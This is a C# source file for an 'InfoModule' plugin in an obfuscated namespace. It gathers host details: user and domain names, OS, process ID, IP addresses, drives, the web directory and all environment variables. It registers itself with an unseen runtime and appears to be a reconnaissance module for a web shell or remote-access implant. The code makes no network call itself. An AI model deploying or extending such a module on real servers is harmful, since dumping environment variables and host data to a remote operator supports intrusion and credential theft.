using System;
using System.Collections;
using System.Collections.Generic;
using System.Diagnostics;
using System.IO;
using System.Net;
using System.Reflection;
using System.Runtime.InteropServices;
using System.Text;
using System.Threading;
using System.Data;
using System.Data.Common;
using System.Drawing;
using System.Drawing.Imaging;
using System.IO.Compression;
using System.Net.Sockets;
using System.Security.Principal;
using System.CodeDom.Compiler;
using System.Security.Cryptography;
using System.Text.RegularExpressions;
using System.Web;
using System.Web.Hosting;
using System.Web.Caching;
using System.Xml;
using Microsoft.CSharp;
using Microsoft.Win32;

namespace Kx7Qm
{
    public sealed class InfoModule
    {
        public object ping(IDictionary<string, object> args)
        {
            Dictionary<string, object> d = new Dictionary<string, object>();
            d["status"] = "ok";
            d["runtime"] = "dotnet";
            d["timestamp"] = (long)(DateTime.UtcNow - new DateTime(1970, 1, 1, 0, 0, 0, DateTimeKind.Utc)).TotalMilliseconds;
            return d;
        }

        public object basic(IDictionary<string, object> args)
        {
            Dictionary<string, object> d = new Dictionary<string, object>();
            string os = Environment.OSVersion.VersionString;
            string user = Environment.UserName;
            bool is64 = IntPtr.Size == 8;
            string dir = Environment.CurrentDirectory;
            d["machineName"] = Environment.MachineName;
            d["hostName"] = Environment.MachineName;
            d["userName"] = user;
            d["domainName"] = Environment.UserDomainName;
            d["osVersion"] = os;
            d["os"] = os;
            d["osName"] = os;
            d["javaVersion"] = "";
            d["clrVersion"] = Environment.Version.ToString();
            d["is64BitProcess"] = is64;
            d["is64BitOS"] = is64;
            d["arch"] = is64 ? "64" : "32";
            d["processId"] = Process.GetCurrentProcess().Id.ToString();
            d["processorCount"] = Environment.ProcessorCount;
            d["currentDir"] = dir;
            d["cwd"] = dir;
            d["tempDir"] = Path.GetTempPath();
            d["runtimeDir"] = dir;
            d["javaHome"] = "";
            d["webDir"] = dir;
            d["serverSoftware"] = "";
            List<object> ips = new List<object>();
            try
            {
                IPHostEntry he = Dns.GetHostEntry(Dns.GetHostName());
                foreach (IPAddress ip in he.AddressList)
                {
                    if (ip.AddressFamily == System.Net.Sockets.AddressFamily.InterNetwork) ips.Add(ip.ToString());
                }
            }
            catch (Exception)
            {
            }
            d["ips"] = ips;
            List<object> drives = new List<object>();
            try
            {
                string[] roots = Directory.GetLogicalDrives();
                for (int i = 0; i < roots.Length; i++) drives.Add(roots[i]);
            }
            catch (Exception)
            {
            }
            d["drives"] = drives;
            Dictionary<string, object> env = new Dictionary<string, object>();
            try
            {
                foreach (DictionaryEntry e in Environment.GetEnvironmentVariables()) env[Convert.ToString(e.Key)] = Convert.ToString(e.Value);
            }
            catch (Exception)
            {
            }
            d["env"] = env;
            Dictionary<string, object> props = new Dictionary<string, object>();
            try
            {
                foreach (PropertyInfo pi in typeof(Environment).GetProperties(BindingFlags.Public | BindingFlags.Static))
                {
                    try
                    {
                        if (pi.GetIndexParameters().Length > 0) continue;
                        props[pi.Name] = Convert.ToString(pi.GetValue(null, null));
                    }
                    catch (Exception)
                    {
                    }
                }
            }
            catch (Exception)
            {
            }
            d["systemProperties"] = props;
            d["timestamp"] = (long)(DateTime.UtcNow - new DateTime(1970, 1, 1, 0, 0, 0, DateTimeKind.Utc)).TotalMilliseconds;
            d["success"] = true;
            return d;
        }

        public object props(IDictionary<string, object> args)
        {
            Dictionary<string, object> p = new Dictionary<string, object>();
            try
            {
                foreach (PropertyInfo pi in typeof(Environment).GetProperties(BindingFlags.Public | BindingFlags.Static))
                {
                    try
                    {
                        if (pi.GetIndexParameters().Length > 0) continue;
                        p[pi.Name] = Convert.ToString(pi.GetValue(null, null));
                    }
                    catch (Exception)
                    {
                    }
                }
            }
            catch (Exception)
            {
            }
            Dictionary<string, object> d = new Dictionary<string, object>();
            d["success"] = true;
            d["properties"] = p;
            return d;
        }

        public object env(IDictionary<string, object> args)
        {
            Dictionary<string, object> envMap = new Dictionary<string, object>();
            try
            {
                foreach (DictionaryEntry e in Environment.GetEnvironmentVariables()) envMap[Convert.ToString(e.Key)] = Convert.ToString(e.Value);
            }
            catch (Exception)
            {
            }
            Dictionary<string, object> d = new Dictionary<string, object>();
            d["success"] = true;
            d["env"] = envMap;
            return d;
        }
    }

    public static class ExtEntry
    {
        public static void Register()
        {
            Runtime.RegisterModule("info", new InfoModule());
        }
    }
}
